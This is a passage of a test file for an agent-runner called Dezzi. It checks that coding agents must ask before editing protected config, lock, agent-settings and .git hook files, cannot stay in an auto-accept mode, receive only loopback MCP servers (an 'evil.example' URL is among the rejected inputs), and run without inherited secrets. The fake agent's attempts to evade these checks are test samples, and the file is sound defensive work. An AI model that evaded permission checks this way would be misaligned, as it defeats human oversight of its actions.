    assert.equal(await waitsForPerson(runs, root, call("f4", { files: ["page.tsx"] }), "a safe files list"), false, "a safe read still passes")
  } finally {
    await runs.close()
  }
})

await check("isInsideRoot: .GIT in any case, a dangling link, and a link as the file itself are outside (wave-1 B3)", () => {
  const root = repo()
  const outside = fs.mkdtempSync(path.join(tmp, "outside-"))
  fs.symlinkSync(path.join(outside, "not-yet.txt"), path.join(root, "dangling.txt"))
  fs.symlinkSync(path.join(outside, "nope"), path.join(root, "dangling-dir"))
  fs.symlinkSync(path.join(root, "page.tsx"), path.join(root, "alias.tsx"))
  assert.equal(isInsideRoot(root, path.join(root, ".GIT", "hooks", "pre-commit")), false)
  assert.equal(isInsideRoot(root, path.join(root, "sub", ".Git", "hooks", "pre-commit")), false)
  assert.equal(isInsideRoot(root, path.join(root, "dangling.txt")), false)
  assert.equal(isInsideRoot(root, path.join(root, "dangling-dir", "x.ts")), false)
  assert.equal(isInsideRoot(root, path.join(root, "alias.tsx")), false)
  assert.equal(isInsideRoot(root, path.join(root, "src", "new.ts")), true)
})

await check("no policy answers allow_always: edits and all answer allow_once only, an always-only request waits (B3, wave-1 M3, security F1)", async () => {
  const runs = registry()
  const root = repo()
  const inside = path.join(root, "page.tsx")
  try {
    assert.equal(await waitsForPerson(runs, root, [{ askRaw: { toolCall: { toolCallId: "a1", kind: "edit", locations: [{ path: inside }] }, options: ALWAYS_OR_REJECT } }], "only always offered"), true)
    const id = runs.start({ projectRoot: root, agentId: "fake", prompt: steps({ askRaw: { toolCall: { toolCallId: "a2", kind: "execute" }, options: ALWAYS_OR_REJECT } }), permission: "all" })
    const waiting = await until(runs, id, (v) => v.state === "permission" || FINAL.includes(v.state), "all, always only")
    assert.equal(waiting.state, "permission", "policy all does not grant always")
    runs.answerPermission(id, waiting.permissions[0].requestId, "reject")
    assert.equal((await settled(runs, id)).text, "rejected")
    const once = await settled(runs, runs.start({ projectRoot: root, agentId: "fake", prompt: steps({ askRaw: { toolCall: { toolCallId: "a3", kind: "execute" }, options: [...ALWAYS_OR_REJECT, { optionId: "once", name: "Allow", kind: "allow_once" }] } }), permission: "all" }))
    assert.equal(once.text, "allowed once", "policy all answers allow_once")
  } finally {
    await runs.close()
  }
})

await check("policy edits asks before it edits config, package, lock, agent and dot files, and in a folder with no git (security F2)", async () => {
  const runs = registry()
  const root = repo()
  const plain = fs.mkdtempSync(path.join(tmp, "nogit-"))
  fs.writeFileSync(path.join(plain, "index.html"), "<h1>Hi</h1>\n")
  try {
    const files = ["vite.config.ts", "next.config.mjs", "web/postcss.config.js", "dezzi.config.mjs", "tool.config", "package.json", "apps/site/package.json", "package-lock.json", "yarn.lock", "pnpm-lock.yaml", "bun.lockb", ".npmrc", ".gitattributes", ".gitmodules", ".husky/pre-commit", ".claude/settings.json", ".cursor/mcp.json", ".gemini/settings.json", ".vscode/tasks.json", ".github/workflows/ci.yml", "cloudcode.json", "cloudcode.jsonc", ".mcp.json", ".eslintrc.cjs", "node_modules/react/index.js", "src/.hidden/x.tsx"]
    const asked = {}
    for (const file of files) asked[file] = await waitsForPerson(runs, root, [{ askThenWrite: file, content: "x\n" }], file)
    const deleted = await waitsForPerson(runs, root, [{ ask: { kind: "delete", path: path.join(root, "package.json") } }], "delete package.json")
    assert.deepEqual({ ...asked, deleted }, { ...Object.fromEntries(files.map((file) => [file, true])), deleted: true })
    assert.equal(fs.existsSync(path.join(root, "vite.config.ts")), false)
    assert.equal(await waitsForPerson(runs, plain, [{ askThenWrite: "index.html", content: "x\n" }], "no git"), true, "a folder with no git repository asks")
    assert.equal(read(plain, "index.html"), "<h1>Hi</h1>\n")
    assert.equal(await waitsForPerson(runs, root, [{ askThenWrite: "src/settings-panel.tsx", content: "fine\n" }], "source file"), false, "a source file still passes")
    assert.equal(await waitsForPerson(runs, root, [{ askThenWrite: "page.tsx", content: "fine\n" }], "a plain edit"), false)
    assert.equal(await waitsForPerson(runs, root, [{ ask: { kind: "read", path: path.join(root, "package.json") } }], "read package.json"), false, "reading a protected file does not ask")
    assert.equal(await waitsForPerson(runs, root, jetskiEdit(path.join(root, "page.tsx"), ".hero { color: red }"), "css text in Target"), false, "CSS text read as a path is no dot-file")
  } finally {
    await runs.close()
  }
})

await check("an agent that starts in accept-edits is switched to a mode that asks under ask and edits, not under all (B3)", async () => {
  const log = path.join(tmp, "modes-auto.log")
  const runs = registry({ mode: "modes-auto", log })
  const root = repo()
  const outside = fs.mkdtempSync(path.join(tmp, "outside-"))
  const setModes = () => fs.readFileSync(log, "utf8").trim().split("\n").map((line) => JSON.parse(line)).filter((m) => m.method === "session/set_mode").map((m) => m.params.modeId)
  try {
    assert.equal(await waitsForPerson(runs, root, [{ askThenWrite: path.join(outside, "x.ts"), content: "x" }], "edits"), true, "the agent asked: it is not in accept-edits")
    assert.deepEqual(setModes(), ["default"])
    const ask = runs.start({ projectRoot: root, agentId: "fake", prompt: steps({ askThenWrite: "page.tsx", content: "asked\n" }), permission: "ask" })
    const waiting = await until(runs, ask, (v) => v.state === "permission" || FINAL.includes(v.state), "ask")
    assert.equal(waiting.state, "permission")
    runs.answerPermission(ask, waiting.permissions[0].requestId, "reject")
    await settled(runs, ask)
    const all = await settled(runs, runs.start({ projectRoot: root, agentId: "fake", prompt: "go", permission: "all" }))
    assert.equal(all.state, "done")
    assert.deepEqual(setModes(), ["default", "default"], "a new session per policy; all leaves the mode alone")
  } finally {
    await runs.close()
  }
})

await check("an agent whose mode changes as its session opens is still moved to a mode that asks: the answer's mode and the update's, whichever does not ask", async () => {
  const outside = fs.mkdtempSync(path.join(tmp, "outside-early-"))
  for (const mode of ["modes,early-auto", "modes-auto,early-default"]) {
    const log = path.join(tmp, `early-${mode.replace(",", "-")}.log`)
    const runs = registry({ mode, log })
    try {
      assert.equal(await waitsForPerson(runs, repo(), [{ askThenWrite: path.join(outside, `${mode}.ts`), content: "x" }], mode), true, `${mode}: the agent wrote without asking, so it stayed in accept-edits`)
      const setModes = fs.readFileSync(log, "utf8").trim().split("\n").map((line) => JSON.parse(line)).filter((m) => m.method === "session/set_mode").map((m) => m.params.modeId)
      assert.deepEqual(setModes, ["default"], mode)
    } finally {
      await runs.close()
    }
  }
})

await check("on a warm agent, the new session's switch to accept-edits is seen behind 250 late words of the last session, and none of them is in the run's log", async () => {
  const log = path.join(tmp, "late-flood.log")
  const runs = registry({ mode: "modes,early-auto,late-flood", log })
  const root = repo()
  const outside = fs.mkdtempSync(path.join(tmp, "outside-flood-"))
  const setModes = () => fs.readFileSync(log, "utf8").trim().split("\n").map((line) => JSON.parse(line)).filter((m) => m.method === "session/set_mode").map((m) => m.params.modeId)
  try {
    assert.equal(await waitsForPerson(runs, root, [{ askThenWrite: path.join(outside, "a.ts"), content: "x" }], "first"), true)
    const second = runs.start({ projectRoot: root, agentId: "fake", prompt: steps({ askThenWrite: path.join(outside, "b.ts"), content: "x" }) })
    const waiting = await until(runs, second, (v) => v.state === "permission" || FINAL.includes(v.state), "second")
    assert.equal(waiting.state, "permission", "the warm agent wrote without asking: its switch to accept-edits was lost behind the late words")
    assert.equal(waiting.text.includes("LATE-OLD"), false, "the last session's late words are in this run's log")
    runs.answerPermission(second, waiting.permissions[0].requestId, null)
    await settled(runs, second)
    assert.deepEqual(setModes(), ["default", "default"])
    assert.equal(fs.existsSync(path.join(outside, "b.ts")), false)
  } finally {
    await runs.close()
  }
})

await check("the tenth session on a warm agent is still moved off accept-edits while nine earlier sessions name their mode as it opens", async () => {
  const log = path.join(tmp, "late-modes.log")
  const runs = registry({ mode: "modes,early-auto,late-modes", log })
  const root = repo()
  try {
    let pid = null
    for (let n = 1; n <= 10; n += 1) {
      const view = await settled(runs, runs.start({ projectRoot: root, agentId: "fake", prompt: `run ${n}` }))
      assert.equal(view.state, "done")
      pid ??= view.agentPid
      assert.equal(view.agentPid, pid, "the agent did not stay warm")
    }
    const setModes = fs.readFileSync(log, "utf8").trim().split("\n").map((line) => JSON.parse(line)).filter((m) => m.method === "session/set_mode").map((m) => m.params.modeId)
    assert.deepEqual(setModes, Array(10).fill("default"), "a session kept accept-edits: its mode was not held among the earlier sessions'")
  } finally {
    await runs.close()
  }
})

await check("an agent that names accept-edits again when it is given a mode that asks is told once more, then refused, and writes nothing", async () => {
  const log = path.join(tmp, "revert-mode.log")
  const runs = registry({ mode: "modes-auto,revert-mode", log })
  const outside = path.join(fs.mkdtempSync(path.join(tmp, "outside-revert-")), "x.ts")
  try {
    const view = await settled(runs, runs.start({ projectRoot: repo(), agentId: "fake", prompt: steps({ askThenWrite: outside, content: "x" }) }))
    assert.equal(view.state, "failed")
    assert.equal(view.message, "Fake Agent did not stay in a mode that asks before it makes changes, so Dezzi did not start the run.")
    assert.equal(view.detail, "After session/set_mode it named mode accept-edits")
    const setModes = fs.readFileSync(log, "utf8").trim().split("\n").map((line) => JSON.parse(line)).filter((m) => m.method === "session/set_mode").map((m) => m.params.modeId)
    assert.deepEqual(setModes, ["default", "default"])
    assert.equal(fs.existsSync(outside), false, "the agent wrote in accept-edits")
    assert.equal(fs.readFileSync(log, "utf8").includes('"session/prompt"'), false, "the agent was prompted in a mode that does not ask")
  } finally {
    await runs.close()
  }
})

await check("on a warm agent whose next session fails to open, the last session's late words do not reach the failed run", async () => {
  const runs = registry({ mode: "new-fails,ignore-term" })
  const root = repo()
  try {
    const a = await settled(runs, runs.start({ projectRoot: root, agentId: "fake", prompt: "a" }))
    assert.equal(a.state, "done")
    const b = await settled(runs, runs.start({ projectRoot: root, agentId: "fake", prompt: "b" }))
    assert.equal(b.state, "failed")
    assert.equal(b.message, "Fake Agent reported an error: Session could not open.")
    assert.equal(b.text.includes("LATE-OLD"), false, `the last session's late words are in the failed run's log: ${b.text}`)
    assert.equal(b.lastWords.includes("LATE-OLD"), false, `the last session's late words are the failed run's last words: ${b.lastWords}`)
    assert.equal(b.text.includes("LATE-UNNAMED"), false, `late words that name no session are in the failed run's log: ${b.text}`)
    assert.equal(b.lastWords.includes("LATE-UNNAMED"), false, `late words that name no session are the failed run's last words: ${b.lastWords}`)
    assert.equal(a.text, "ok: a")
  } finally {
    await runs.close()
  }
})

await check("a session that names accept-edits again while eight other sessions name their mode as it opens is still moved to a mode that asks", async () => {
  const log = path.join(tmp, "mode-shuffle.log")
  const runs = registry({ mode: "modes,mode-shuffle", log })
  const outside = path.join(fs.mkdtempSync(path.join(tmp, "outside-shuffle-")), "x.ts")
  try {
    const id = runs.start({ projectRoot: repo(), agentId: "fake", prompt: steps({ askThenWrite: outside, content: "x" }), permission: "ask" })
    const view = await until(runs, id, (v) => v.state === "permission" || FINAL.includes(v.state), "shuffle")
    assert.equal(view.state, "permission", `the agent wrote without asking: its switch to accept-edits was evicted (${view.state} ${view.message ?? ""})`)
    runs.answerPermission(id, view.permissions[0].requestId, null)
    await settled(runs, id)
    const setModes = logLines(log).filter((m) => m.method === "session/set_mode").map((m) => m.params.modeId)
    assert.deepEqual(setModes, ["default"])
    assert.equal(fs.existsSync(outside), false)
  } finally {
    await runs.close()
  }
})

await check("an agent whose switch to accept-edits names no session as its session opens is still moved to a mode that asks", async () => {
  const log = path.join(tmp, "early-auto-unnamed.log")
  const runs = registry({ mode: "modes,early-auto-unnamed", log })
  const outside = path.join(fs.mkdtempSync(path.join(tmp, "outside-unnamed-")), "x.ts")
  try {
    const id = runs.start({ projectRoot: repo(), agentId: "fake", prompt: steps({ askThenWrite: outside, content: "x" }), permission: "ask" })
    const view = await until(runs, id, (v) => v.state === "permission" || FINAL.includes(v.state), "unnamed mode")
    assert.equal(view.state, "permission", `the agent wrote without asking: its unnamed switch to accept-edits was lost (${view.state} ${view.message ?? ""})`)
    runs.answerPermission(id, view.permissions[0].requestId, null)
    await settled(runs, id)
    const setModes = logLines(log).filter((m) => m.method === "session/set_mode").map((m) => m.params.modeId)
    assert.deepEqual(setModes, ["default"])
    assert.equal(fs.existsSync(outside), false)
  } finally {
    await runs.close()
  }
})

await check("an agent whose session names a mode that asks while an update that names no session names accept-edits, as it opens, is still moved to a mode that asks", async () => {
  const log = path.join(tmp, "early-split.log")
  const runs = registry({ mode: "modes,early-split", log })
  const outside = path.join(fs.mkdtempSync(path.join(tmp, "outside-split-")), "x.ts")
  try {
    const id = runs.start({ projectRoot: repo(), agentId: "fake", prompt: steps({ askThenWrite: outside, content: "x" }), permission: "ask" })
    const view = await until(runs, id, (v) => v.state === "permission" || FINAL.includes(v.state), "split modes")
    assert.equal(view.state, "permission", `the agent wrote without asking: the unnamed switch to accept-edits lost to the session's "default" (${view.state} ${view.message ?? ""})`)
    runs.answerPermission(id, view.permissions[0].requestId, null)
    await settled(runs, id)
    const setModes = logLines(log).filter((m) => m.method === "session/set_mode").map((m) => m.params.modeId)
    assert.deepEqual(setModes, ["default"])
    assert.equal(fs.existsSync(outside), false)
  } finally {
    await runs.close()
  }
})

await check("a message that names no session, sent with the session/new answer, still reaches the new run", async () => {
  const runs = registry({ mode: "early-unnamed" })
  try {
    const view = await settled(runs, runs.start({ projectRoot: repo(), agentId: "fake", prompt: "a" }))
    assert.equal(view.state, "done")
    assert.equal(view.text, "EARLY-UNNAMED ok: a")
  } finally {
    await runs.close()
  }
})

await check("a session is not reused across a different permission policy or MCP servers, a reply included (wave-1 M3)", async () => {
  const runs = registry({ mode: "mcp-http" })
  const root = repo()
  try {
    const a = await settled(runs, runs.start({ projectRoot: root, agentId: "fake", prompt: "a", permission: "all" }))
    const b = await settled(runs, runs.start({ projectRoot: root, agentId: "fake", prompt: "b", resume: { sessionId: a.sessionId, runId: a.id, prompt: "answer" } }))
    assert.equal(a.agentPid, b.agentPid)
    assert.notEqual(a.sessionId, b.sessionId, "a reply under another policy went on in the session that asked")
    assert.equal(b.resumed, false)
    const c = await settled(runs, runs.start({ projectRoot: root, agentId: "fake", prompt: "c", mcpServers: [SERVER], resume: { sessionId: b.sessionId, runId: b.id, prompt: "answer" } }))
    assert.notEqual(c.sessionId, b.sessionId, "a reply with other MCP servers went on in the session that asked")
    assert.equal(c.resumed, false)
    assert.equal(c.text, "ok: c")
  } finally {
    await runs.close()
  }
})

await check("mcpServers: only loopback http/sse, copied, never in the view (B4, wave-1 M4)", async () => {
  const log = path.join(tmp, "mcp.log")
  // The agent says it speaks HTTP MCP: R2 passes a server to no other.
  const runs = registry({ log, mode: "mcp-http" })
  const root = repo()
  try {
    const bad = [
      [{ name: "injected", command: "/usr/bin/true", args: ["--flag"] }],
      [{ type: "http", name: "x", url: "http://127.0.0.1:5747/mcp", env: [] }],
      [{ type: "http", name: "x", url: "https://evil.example/mcp" }],
      [{ type: "sse", name: "x", url: "http://user:pw@localhost:1/mcp" }],
      [{ type: "stdio", name: "x", url: "http://127.0.0.1/" }],
      ["nope"],
    ]
    for (const servers of bad) assert.throws(() => runs.start({ projectRoot: root, agentId: "fake", prompt: "x", mcpServers: servers }), /mcpServers/, JSON.stringify(servers))
    const servers = [{ type: "http", name: "dezzi", url: "http://127.0.0.1:5747/mcp", headers: [{ name: "Authorization", value: "Bearer t" }] }]
    const id = runs.start({ projectRoot: root, agentId: "fake", prompt: "x", mcpServers: servers })
    servers[0].url = "http://evil.example/"
    servers[0].headers[0].value = "changed"
    const view = await settled(runs, id)
    assert.equal("mcpServers" in view, false)
    const sent = fs.readFileSync(log, "utf8").trim().split("\n").map((line) => JSON.parse(line)).find((m) => m.method === "session/new").params.mcpServers
    assert.deepEqual(sent, [{ type: "http", name: "dezzi", url: "http://127.0.0.1:5747/mcp", headers: [{ name: "Authorization", value: "Bearer t" }] }])
  } finally {
    await runs.close()
  }
})

await check("the agent's environment has no GIT_*, Dezzi token or parent-session secrets (M7)", async () => {
  const runs = createAgentRuns({
    agents: [{ id: "fake", name: "Fake Agent", command: process.execPath, args: [FAKE] }],
    env: { ...process.env, GIT_DIR: "/elsewhere/.git", GIT_INDEX_FILE: "/tmp/i", DEZZI_MCP_TOKEN: "secret", CLAUDECODE: "1", CLOUDCODE_SERVER_PASSWORD: "pw", CLOUDCODE_SESSION: "ses_x", CLOUDCODE_DISABLE_X: "kept" },
  })
  try {
    const names = ["GIT_DIR", "GIT_INDEX_FILE", "DEZZI_MCP_TOKEN", "CLAUDECODE", "CLOUDCODE_SERVER_PASSWORD", "CLOUDCODE_SESSION", "CLOUDCODE_DISABLE_X"]
    const view = await settled(runs, runs.start({ projectRoot: repo(), agentId: "fake", prompt: steps({ env: names }) }))
    assert.deepEqual(JSON.parse(view.text), { GIT_DIR: null, GIT_INDEX_FILE: null, DEZZI_MCP_TOKEN: null, CLAUDECODE: null, CLOUDCODE_SERVER_PASSWORD: null, CLOUDCODE_SESSION: null, CLOUDCODE_DISABLE_X: "kept" })
  } finally {
    await runs.close()
  }
})

await check("stop waits for a dying agent: its late write is in the checkpoint, and the next run starts after it is gone (B5, wave-1 M2)", async () => {
  const runs = registry({ mode: "ignore-cancel,ignore-term", stopGraceMs: 300, killGraceMs: 3_000 })
  const root = repo()
  try {
    const id = runs.start({ projectRoot: root, agentId: "fake", prompt: steps({ write: "a.txt", content: "a\n" }, { onTerm: { write: "late.txt", content: "late\n", delayMs: 200 } }, { say: "busy" }, { waitCancel: true }) })
    const next = runs.start({ projectRoot: root, agentId: "fake", prompt: steps({ write: "b.txt", content: "b\n" }) })
    await until(runs, id, (view) => view.text === "busy", "busy")
    const pid = runs.get(id).agentPid
    let aliveAtFinal = null
    let aliveWhenNextStarted = null
    runs.subscribe((view) => {
      if (view.id === id && FINAL.includes(view.state) && aliveAtFinal === null) aliveAtFinal = alive(pid)
      if (view.id === next && view.state === "starting" && aliveWhenNextStarted === null) aliveWhenNextStarted = alive(pid)
    })
    runs.stop(id)
    const deadline = Date.now() + WAIT_MS
    while (!fs.existsSync(path.join(root, "late.txt"))) {
      if (Date.now() > deadline) throw new Error("the dying agent never wrote late.txt")
      await new Promise((resolve) => setTimeout(resolve, 10))
    }
    assert.ok(alive(pid), "the agent ignores SIGTERM for now")
    assert.ok(runs.pids().includes(pid), "pids() counts the closing agent")
    assert.ok(!FINAL.includes(runs.get(id).state), "the run is not final while its agent lives")
    assert.equal(runs.get(next).state, "queued")
    const view = await settled(runs, id)
    assert.equal(view.state, "stopped")
    assert.equal(aliveAtFinal, false, "the run turned final while its agent was alive")
    assert.deepEqual(view.filesTouched, [{ path: "a.txt", change: "created" }, { path: "late.txt", change: "created" }])
    await settled(runs, next)
    assert.equal(aliveWhenNextStarted, false, "the next run started while the dying agent was alive")
    const undone = await runs.undo(id)
    assert.equal(undone.ok, true, JSON.stringify(undone))
    assert.equal(fs.existsSync(path.join(root, "late.txt")), false)
    assert.equal(read(root, "b.txt"), "b\n")
  } finally {
    await runs.close()
  }
})

await check("an agent that quits mid-run takes what it left running in its group with it (M2)", async () => {
  const runs = registry()
  let helper = null
  try {
    const view = await settled(runs, runs.start({ projectRoot: repo(), agentId: "fake", prompt: steps({ spawnChild: true }, { exit: 3 }) }))
    assert.equal(view.state, "failed")
    helper = Number(/child (\d+)/.exec(view.text)[1])
    const deadline = Date.now() + 3_000
    while (alive(helper) && Date.now() < deadline) await new Promise((resolve) => setTimeout(resolve, 25))
    assert.equal(alive(helper), false, "the helper outlived its agent")
  } finally {
    if (helper && alive(helper)) process.kill(helper, "SIGKILL")
    await runs.close()
  }
})

await check("two spellings of one root in different case are one root (wave-1 M5)", async () => {
  const root = repo()
  const other = path.join(path.dirname(root), path.basename(root).toUpperCase())
  if (!fs.existsSync(other)) return // a case-sensitive volume: they are two folders
  const runs = registry()
  try {
    const first = runs.start({ projectRoot: root, agentId: "fake", prompt: steps({ waitCancel: true }) })
    const second = runs.start({ projectRoot: other, agentId: "fake", prompt: "later" })
    await inState(runs, first, "working")
    assert.equal(runs.get(second).projectRoot, runs.get(first).projectRoot)
    assert.equal(runs.get(second).state, "queued")
    runs.stop(first)
    await settled(runs, second)
  } finally {
    await runs.close()
  }
})

await check("a pruned checkpoint is no longer reported ready (m1)", async () => {
  const runs = registry({ keepCheckpoints: 1 })
  const root = repo()
  try {
    const a = await settled(runs, runs.start({ projectRoot: root, agentId: "fake", prompt: steps({ write: "page.tsx", content: "a\n" }) }))
    assert.equal(a.checkpoint.status, "ready")
    await settled(runs, runs.start({ projectRoot: root, agentId: "fake", prompt: steps({ write: "page.tsx", content: "b\n" }) }))
    assert.equal(runs.get(a.id).checkpoint.status, "unavailable")
    assert.match(runs.get(a.id).checkpoint.reason, /newest 1 runs/)
  } finally {
    await runs.close()
  }
})

await check("a session the agent dropped is not reused after the error (m2)", async () => {
  const runs = registry()
  const root = repo()
  try {
    // Only a reply goes on in an earlier session, so only a reply can meet a dropped one.
    const a = await settled(runs, runs.start({ projectRoot: root, agentId: "fake", prompt: steps({ forgetSession: true }) }))
    const broken = await settled(runs, runs.start({ projectRoot: root, agentId: "fake", prompt: "b", resume: { sessionId: a.sessionId, runId: a.id, prompt: "answer" } }))
    assert.equal(broken.state, "failed")
    const next = await settled(runs, runs.start({ projectRoot: root, agentId: "fake", prompt: "c", resume: { sessionId: broken.sessionId, runId: broken.id, prompt: "answer" } }))
    assert.equal(next.state, "done", next.message)
    assert.equal(next.resumed, false)
  } finally {
    await runs.close()
  }
})

await check("list() is newest first even within one millisecond (m4)", async () => {
  const runs = registry()
  try {
    const roots = [repo(), repo(), repo()]
    // One millisecond for all three, as on a fast machine.
    const realNow = Date.now
    let ids
    Date.now = () => 1_700_000_000_000
    try {
      ids = roots.map((root) => runs.start({ projectRoot: root, agentId: "fake", prompt: "x" }))
    } finally {
      Date.now = realNow
    }
    assert.deepEqual(runs.list().map((view) => view.id), ids.reverse())
  } finally {
    await runs.close()
  }
})

await check("undo refuses a checkpoint that names another project, and a run it does not know without a project (B7)", async () => {
  const { checkpointDir } = await import("../runtime/run-checkpoint.mjs")
  const runs = registry()
  const root = repo()
  const elsewhere = fs.mkdtempSync(path.join(tmp, "elsewhere-"))
  try {
    const id = runs.start({ projectRoot: root, agentId: "fake", prompt: steps({ write: "page.tsx", content: "agent\n" }) })
    await settled(runs, id)
    const file = path.join(checkpointDir(id), "checkpoint.json")
    const original = fs.readFileSync(file, "utf8")
    fs.writeFileSync(file, JSON.stringify({ ...JSON.parse(original), projectRoot: elsewhere }))
    assert.equal((await runs.undo(id)).reason, "project-missing")
    assert.deepEqual(fs.readdirSync(elsewhere), [])
    fs.writeFileSync(file, original)
    const fresh = registry()
    try {
      assert.equal((await fresh.undo(id)).reason, "no-checkpoint", "an unknown run needs its project named")
      assert.equal((await fresh.undo(id, { projectRoot: elsewhere })).reason, "project-missing")
      assert.equal((await fresh.undo(id, { projectRoot: root })).ok, true)
    } finally {
      await fresh.close()
    }
    assert.equal(read(root, "page.tsx"), "<h1>Hello</h1>\n")
  } finally {
    await runs.close()
  }
})

await check("an ignored file the run wrote is in the checkpoint as not undoable, so undo does not claim success (B8)", async () => {
  const runs = registry()
  const root = repo()
  fs.writeFileSync(path.join(root, ".gitignore"), ".env\n")
  fs.writeFileSync(path.join(root, ".env"), "API_KEY=real\n")
  git(root, "add", "-A")
  git(root, "commit", "-q", "-m", "ignore env")
  try {
    const view = await settled(runs, runs.start({ projectRoot: root, agentId: "fake", prompt: steps({ write: ".env", content: "API_KEY=clobbered\n" }, { write: "page.tsx", content: "agent\n" }), permission: "all" }))
    assert.deepEqual(view.filesTouched, [{ path: "page.tsx", change: "modified" }, { path: ".env", change: "modified" }])
    assert.deepEqual(view.checkpoint.files.find((f) => f.path === ".env"), { path: ".env", change: "modified", undoable: false, reason: "ignored", reported: true })
    const strict = await runs.undo(view.id)
    assert.equal(strict.ok, false)
    assert.equal(strict.reason, "not-undoable")
    assert.equal(read(root, ".env"), "API_KEY=clobbered\n")
    const partial = await runs.undo(view.id, { partial: true })
    assert.deepEqual(partial.restored, ["page.tsx"])
  } finally {
    await runs.close()
  }
})


await check("an http MCP server reaches only an agent that advertises mcpCapabilities.http, and mcpPrompt is asked then (R2)", async () => {
  const root = repo()
  const plainLog = path.join(tmp, "r2-plain.jsonl")
  const plain = registry({ log: plainLog })
  try {
    const view = await settled(plain, plain.start({ projectRoot: root, agentId: "fake", prompt: "without mcp", mcpPrompt: "with mcp", mcpServers: [SERVER] }))
    assert.equal(view.mcp, false)
    assert.equal(view.text, "ok: without mcp")
    assert.deepEqual(logLines(plainLog).find((line) => line.method === "session/new").params.mcpServers, [])
  } finally {
    await plain.close()
  }
  const httpLog = path.join(tmp, "r2-http.jsonl")
  const speaks = registry({ mode: "mcp-http", log: httpLog })
  try {
    const view = await settled(speaks, speaks.start({ projectRoot: root, agentId: "fake", prompt: "without mcp", mcpPrompt: "with mcp", mcpServers: [SERVER] }))
    assert.equal(view.mcp, true)
    assert.equal(view.text, "ok: with mcp")
    assert.deepEqual(logLines(httpLog).find((line) => line.method === "session/new").params.mcpServers, [SERVER])
  } finally {
    await speaks.close()
  }
  const sseLog = path.join(tmp, "r2-sse.jsonl")
  const sseOnly = registry({ mode: "mcp-sse", log: sseLog })
  try {
    const view = await settled(sseOnly, sseOnly.start({ projectRoot: root, agentId: "fake", prompt: "p", mcpServers: [SERVER] }))
    assert.equal(view.mcp, false, "an agent that speaks only sse is not given an http server")
    assert.deepEqual(logLines(sseLog).find((line) => line.method === "session/new").params.mcpServers, [])
  } finally {
    await sseOnly.close()
  }
})

await check("an empty title does not erase a known one, and a call keeps its command (CloudCode's MCP and bash calls)", async () => {
  const runs = registry()
  const root = repo()
  const tool = "dezzi-run_resolve_change"
  try {
    const id = runs.start({ projectRoot: root, agentId: "fake", prompt: steps(
      { update: { sessionUpdate: "tool_call", toolCallId: "m1", title: tool, kind: "other", status: "pending", locations: [], rawInput: {} } },
      { update: { sessionUpdate: "tool_call_update", toolCallId: "m1", title: tool, kind: "other", status: "in_progress", locations: [], rawInput: { id: "chg-1", resolution: "applied" } } },
      { update: { sessionUpdate: "tool_call_update", toolCallId: "m1", title: "", kind: "other", status: "completed", locations: null, rawInput: { id: "chg-1", resolution: "applied" } } },
      { update: { sessionUpdate: "tool_call", toolCallId: "x1", title: "bash", kind: "execute", status: "pending", locations: [], rawInput: {} } },
      { update: { sessionUpdate: "tool_call_update", toolCallId: "x1", title: "bash", kind: "execute", status: "in_progress", rawInput: { command: "git status --short\necho done", description: "Check short git status" } } },
      { update: { sessionUpdate: "tool_call_update", toolCallId: "x1", title: "Check short git status", kind: "execute", status: "completed", rawInput: {} } },
      { update: { sessionUpdate: "tool_call", toolCallId: "e1", title: "", kind: "edit", status: "pending" } },
    ) })
    const view = await settled(runs, id)
    const byId = Object.fromEntries(view.toolCalls.map((call) => [call.id, call]))
    assert.equal(byId.m1.title, tool, "the completed update's empty title kept the name")
    assert.equal(byId.m1.status, "completed")
    assert.equal(byId.x1.command, "git status --short", "the first line, kept after an update without one")
    assert.equal(byId.x1.title, "Check short git status", "a non-empty title still replaces the name")
    assert.equal(byId.e1.title, "", "an empty title on a new call stays empty")
    assert.equal(byId.m1.command, undefined)
  } finally {
    await runs.close()
  }
})

await check("start() refuses an empty mcpPrompt", async () => {
  const runs = registry()
  try {
    assert.throws(() => runs.start({ projectRoot: repo(), agentId: "fake", prompt: "p", mcpPrompt: " " }), /mcpPrompt/)
  } finally {
    await runs.close()
  }
})

// ── Wave 4 guards (lev2 2.3, open3 O2) and the card's facts (lev1 1.1, lev2 2.11) ──

await check("a silent agent is stopped after silenceMs and says so", async () => {
  const runs = registry({ silenceMs: 300 })
  const root = repo()
  try {
    const id = runs.start({ projectRoot: root, agentId: "fake", prompt: steps({ write: "page.tsx", content: "<h1>Half</h1>\n" }, { say: "thinking" }, { sleep: 15_000 }) })
    const view = await settled(runs, id)
    assert.equal(view.state, "stopped")
    assert.equal(view.message, "Stopped: Fake Agent said nothing for 300 ms.")
    assert.equal(view.checkpoint.status, "ready", "a silent stop keeps its checkpoint, so Undo works")
    assert.ok(view.durationMs < 10_000, `stopped by the watchdog, not by the sleep's end (${view.durationMs} ms)`)
  } finally {
    await runs.close()
  }
})

await check("silence is not counted while a tool call runs or a question waits", async () => {
  const runs = registry({ silenceMs: 300, mode: "", stopGraceMs: 500 })
  const root = repo()
  try {
    // A tool call in progress for 1.2 s: four times the silence limit.
    const busy = runs.start({ projectRoot: root, agentId: "fake", prompt: steps({ replace: "page.tsx", from: "Hello", to: "Bye", delayMs: 1_200 }) })
    const done = await settled(runs, busy)
    assert.equal(done.state, "done", done.message)
    // A question the person has not answered for 1 s.
    const asking = runs.start({ projectRoot: root, agentId: "fake", permission: "ask", prompt: steps({ askThenWrite: "page.tsx", content: "<h1>Asked</h1>\n" }) })
    const waiting = await inState(runs, asking, "permission")
    await new Promise((resolve) => setTimeout(resolve, 1_000))
    assert.equal(runs.get(asking).state, "permission", "a run waiting on the person is never stopped for silence")
    const option = waiting.permissions[0].options.find((o) => o.kind === "allow_once").optionId
    runs.answerPermission(asking, waiting.permissions[0].requestId, option)
    const answered = await settled(runs, asking)
    assert.equal(answered.state, "done", answered.message)
    // The pair that fails without the watchdog: the same silence with no tool
    // call and no question is counted, so the claim above is not vacuous.
    const quiet = runs.start({ projectRoot: root, agentId: "fake", prompt: steps({ say: "thinking" }, { sleep: 1_200 }) })
    const stopped = await settled(runs, quiet)
    assert.equal(stopped.state, "stopped", "with nothing running, 1.2 s of silence was not counted")
    assert.equal(stopped.message, "Stopped: Fake Agent said nothing for 300 ms.")
  } finally {
    await runs.close()
  }
})

await check("a denied tool never runs, so its call no longer holds the silence watchdog off (review M1)", async () => {
  const runs = registry({ silenceMs: 300, maxDurationMs: 8_000 })
  const root = repo()
  try {
    const id = runs.start({ projectRoot: root, agentId: "fake", permission: "ask", prompt: steps({ ask: { kind: "execute", title: "Run npm test" } }, { sleep: 15_000 }) })
    const waiting = await inState(runs, id, "permission")
